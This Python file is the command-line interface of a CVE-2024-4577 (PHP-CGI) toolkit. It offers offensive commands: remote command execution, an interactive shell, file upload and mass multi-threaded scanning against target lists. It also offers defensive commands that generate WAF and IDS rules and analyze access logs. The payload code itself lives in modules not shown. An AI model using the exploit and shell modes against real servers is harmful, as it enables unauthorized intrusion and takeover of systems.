"""CLI interface for PHP2Shell toolkit."""

from __future__ import annotations

import json
import sys
from importlib.resources import as_file
from pathlib import Path

import click
from rich.console import Console
from rich.panel import Panel

from php2shell.utils.banner import display_banner
from php2shell.utils.logger import setup_logger
from php2shell.utils.package_data import package_data_file
from php2shell.utils.validators import validate_url

console = Console()


@click.group(invoke_without_command=True)
@click.version_option(package_name="php2shell")
@click.option("-v", "--verbose", count=True, help="Increase verbosity (-v info, -vv debug)")
@click.pass_context
def main(ctx: click.Context, verbose: int) -> None:
    """PHP2Shell — CVE-2024-4577 Security Research Toolkit."""
    ctx.ensure_object(dict)
    ctx.obj["verbose"] = verbose
    setup_logger(verbose)
    if ctx.invoked_subcommand not in {"analyze-log", "evaluate"}:
        display_banner()
    if ctx.invoked_subcommand is None:
        click.echo(ctx.get_help())


@main.command()
@click.argument("target")
@click.option(
    "--mode", "-m",
    type=click.Choice(["check", "exec", "shell", "upload", "info"]),
    default="check",
    help="Exploitation mode",
)
@click.option("--command", "-c", default=None, help="Command to execute (exec mode)")
@click.option(
    "--payload", "-p",
    type=click.Choice(["system", "passthru", "shell_exec", "exec", "popen", "proc_open"]),
    default="system",
    help="PHP function for command execution",
)
@click.option("--proxy", default=None, help="HTTP proxy (e.g. http://127.0.0.1:8080)")
@click.option("--timeout", "-t", default=10, help="Request timeout in seconds")
@click.option("--upload-content", default=None, help="Content to upload (upload mode)")
@click.option("--remote-path", default=None, help="Remote path for upload")
def exploit(
    target: str,
    mode: str,
    command: str | None,
    payload: str,
    proxy: str | None,
    timeout: int,
    upload_content: str | None,
    remote_path: str | None,
) -> None:
    """Execute exploit against a target."""
    from php2shell.core.exploit import ExploitEngine
    from php2shell.core.payloads import PayloadType
    from php2shell.core.transport import HTTPTransport

    target = validate_url(target)
    transport = HTTPTransport(timeout=timeout, proxy=proxy)
    payload_type = PayloadType(payload)
    engine = ExploitEngine(target, transport=transport, payload_type=payload_type)

    try:
        if mode == "check":
            status = engine.check()
            if status.vulnerable:
                console.print(f"[bold red][!] VULNERABLE:[/] {status.detail}")
                if status.php_version:
                    console.print(f"    PHP Version: {status.php_version}")
            else:
                console.print(f"[green][+] Not vulnerable:[/] {status.detail}")

        elif mode == "exec":
            if not command:
                console.print("[red]Error:[/] --command/-c is required for exec mode")
                sys.exit(1)
            output = engine.execute(command)
            console.print(output)

        elif mode == "shell":
            engine.interactive_shell()

        elif mode == "upload":
            if not upload_content or not remote_path:
                console.print(
                    "[red]Error:[/] --upload-content and --remote-path are required for upload mode"
                )
                sys.exit(1)
            if engine.upload(upload_content, remote_path):
                console.print(f"[green][+] File uploaded to {remote_path}[/]")
            else:
                console.print("[red][-] Upload failed[/]")

        elif mode == "info":
            info = engine.gather_info()
            if info:
                console.print(Panel(
                    f"OS: {info.os}\nPHP: {info.php_version}\nSAPI: {info.sapi}\n"
                    f"User: {info.user}\nCWD: {info.cwd}\n"
                    f"Disabled: {info.disabled_functions}\nDocRoot: {info.doc_root}",
                    title="[bold]System Information[/]",
                    border_style="cyan",
                ))
            else:
                console.print("[red][-] Could not gather system info[/]")
    finally:
        transport.close()


@main.command()
@click.argument("targets", nargs=-1)
@click.option("--file", "-f", type=click.Path(exists=True), help="File with targets (one per line)")
@click.option("--threads", "-t", default=10, help="Number of concurrent threads")
@click.option(
    "--format", "output_format",
    type=click.Choice(["text", "json", "html"]),
    default="text",
    help="Output format",
)
@click.option("--output", "-o", type=click.Path(), help="Save report to file")
@click.option("--confirm", is_flag=True, help="Enable active exploit confirmation (stage 4)")
def scan(
    targets: tuple[str, ...],
    file: str | None,
    threads: int,
    output_format: str,
    output: str | None,
    confirm: bool,
) -> None:
    """Scan targets for CVE-2024-4577 vulnerability."""
    from concurrent.futures import ThreadPoolExecutor, as_completed

    from php2shell.scanner.detector import VulnerabilityDetector
    from php2shell.scanner.reporter import ScanReporter

    target_list: list[str] = [validate_url(t) for t in targets]
    if file:
        with open(file) as f:
            target_list.extend(validate_url(line.strip()) for line in f if line.strip())

    if not target_list:
        console.print("[red]Error:[/] No targets specified. Provide targets as arguments or via -f")
        sys.exit(1)

    console.print(f"[cyan]Scanning {len(target_list)} target(s)...[/]\n")
    detector = VulnerabilityDetector()
    results = []

    with ThreadPoolExecutor(max_workers=min(threads, len(target_list))) as pool:
        futures = {pool.submit(detector.scan, t, confirm): t for t in target_list}
        for future in as_completed(futures):
            try:
                results.append(future.result())
            except Exception as exc:
                console.print(f"[red]Error scanning {futures[future]}:[/] {exc}")

    reporter = ScanReporter()
    if output_format == "text":
        reporter.report_text(results)
    elif output_format == "json":
        json_output = reporter.report_json(results)
        if output:
            Path(output).write_text(json_output, encoding="utf-8")
            console.print(f"[green]Report saved to {output}[/]")
        else:
            console.print(json_output)
    elif output_format == "html":
        html_output = reporter.report_html(results)
        dest = output or "scan_report.html"
        Path(dest).write_text(html_output, encoding="utf-8")
        console.print(f"[green]HTML report saved to {dest}[/]")

    vuln_count = sum(1 for r in results if r.vulnerable)
    console.print(
        f"\n[bold]Summary:[/] {vuln_count}/{len(results)} targets vulnerable"
    )


@main.command()
@click.option(
    "--type", "rule_type",
    type=click.Choice(["modsecurity", "snort", "suricata", "yara", "sigma", "all"]),
    default="all",
    help="Type of defense rules to generate",
)
@click.option("--output-dir", "-o", type=click.Path(), default=".", help="Output directory")
def defend(rule_type: str, output_dir: str) -> None:
    """Generate defense rules and signatures."""
    from php2shell.defense.ids_signatures import generate_snort_rules, generate_suricata_rules
    from php2shell.defense.waf_rules import generate_modsecurity_rules

    out = Path(output_dir)
    out.mkdir(parents=True, exist_ok=True)

    generated: list[str] = []

    if rule_type in ("modsecurity", "all"):
        path = out / "cve-2024-4577.conf"
        path.write_text(generate_modsecurity_rules(), encoding="utf-8")
        generated.append(str(path))

    if rule_type in ("snort", "all"):
        path = out / "cve-2024-4577-snort.rules"
        path.write_text(generate_snort_rules(), encoding="utf-8")
        generated.append(str(path))

    if rule_type in ("suricata", "all"):
        path = out / "cve-2024-4577-suricata.rules"
        path.write_text(generate_suricata_rules(), encoding="utf-8")
        generated.append(str(path))

    if rule_type in ("yara", "all"):
        resource = package_data_file(
            ("rules", "cve-2024-4577.yar"),
            ("defense", "yara", "cve-2024-4577.yar"),
        )
        try:
            contents = resource.read_text(encoding="utf-8")
        except OSError as exc:
            raise click.ClickException("Packaged YARA rule is missing") from exc
        dest = out / "cve-2024-4577.yar"
        dest.write_text(contents, encoding="utf-8")
        generated.append(str(dest))

    if rule_type in ("sigma", "all"):
        resource = package_data_file(
            ("rules", "cve-2024-4577.yml"),
            ("defense", "sigma", "cve-2024-4577.yml"),
        )
        try:
            contents = resource.read_text(encoding="utf-8")
        except OSError as exc:
            raise click.ClickException("Packaged Sigma rule is missing") from exc
        dest = out / "cve-2024-4577.yml"
        dest.write_text(contents, encoding="utf-8")
        generated.append(str(dest))

    for g in generated:
        console.print(f"[green]  +[/] {g}")
    console.print(f"\n[bold]Generated {len(generated)} defense artifact(s)[/]")


@main.command("analyze-log")
@click.argument(
    "log_path",
    required=False,
    type=click.Path(exists=True, dir_okay=False, path_type=Path),
)
@click.option("--demo", is_flag=True, help="Analyze the bundled sample access log")
@click.option(
    "--format", "output_format",
    type=click.Choice(["text", "jsonl"]),
    default="text",
    show_default=True,
    help="Output format",
)
@click.option(
    "--case", "case_id",
    type=click.Choice(["all", "cve-2024-4577", "config-file-probe"]),
    default="all",
    show_default=True,
    help="Detection case to run",
)
def analyze_log(log_path: Path | None, demo: bool, output_format: str, case_id: str) -> None:
    """Analyze an Apache Combined access log file."""
    from php2shell.defense.log_analyzer import CASE_IDS, analyze_access_log

    if bool(log_path) == demo:
        raise click.UsageError("Provide one log file or use --demo")

    selected_cases = CASE_IDS if case_id == "all" else (case_id,)
    if demo:
        resource = package_data_file(
            ("logs", "demo-access.log"), ("examples", "logs", "demo-access.log")
        )
        with as_file(resource) as demo_path:
            report = analyze_access_log(demo_path, selected_cases)
    elif log_path is not None:
        try:
            report = analyze_access_log(log_path, selected_cases)
        except OSError as exc:
            raise click.ClickException(f"Could not read access log: {exc}") from exc

    if output_format == "jsonl":
        for finding in report.findings:
            click.echo(json.dumps(finding.to_dict(), ensure_ascii=False))
    elif not report.findings:
        click.echo("No findings.")
    else:
        for finding in report.findings:
            indicators = ", ".join(finding.indicators)
            click.echo(
                f"line {finding.line_number} [{finding.case_id}] {finding.status} "
                f"{finding.method} {finding.path} {finding.classification}: {indicators}"
            )

    click.echo(f"Skipped malformed lines: {report.skipped_lines}", err=True)


@main.command("evaluate")
@click.option(
    "--format", "output_format",
    type=click.Choice(["text", "json"]),
    default="text",
    show_default=True,
    help="Output format",
)
@click.option(
    "--case", "case_id",
    type=click.Choice(["all", "cve-2024-4577", "config-file-probe"]),
    default="all",
    show_default=True,
    help="Detection case to evaluate",
)
def evaluate(output_format: str, case_id: str) -> None:
    """Measure detection quality against the bundled labeled dataset."""
    from php2shell.defense.evaluation import evaluate_dataset
    from php2shell.defense.log_analyzer import CASE_IDS

    selected_cases = CASE_IDS if case_id == "all" else (case_id,)
    metrics = evaluate_dataset(case_ids=selected_cases)
    if output_format == "json":
        click.echo(
            json.dumps(
                {case: result.to_dict() for case, result in metrics.items()},
                indent=2,
            )
        )
        return

    for case, result in metrics.items():
        click.echo(
            f"{case}: TP={result.true_positive} FP={result.false_positive} "
            f"FN={result.false_negative} TN={result.true_negative} "
            f"precision={result.precision:.3f} recall={result.recall:.3f}"
        )


@main.command("info")
def show_info() -> None:
    """Show CVE-2024-4577 technical details and Best-Fit mapping table."""
    from php2shell.core.encoder import BestFitEncoder

    mapping = BestFitEncoder.demonstrate_mapping()
    console.print(Panel(
        mapping, title="[bold]CVE-2024-4577 Best-Fit Mapping[/]", border_style="yellow",
    ))
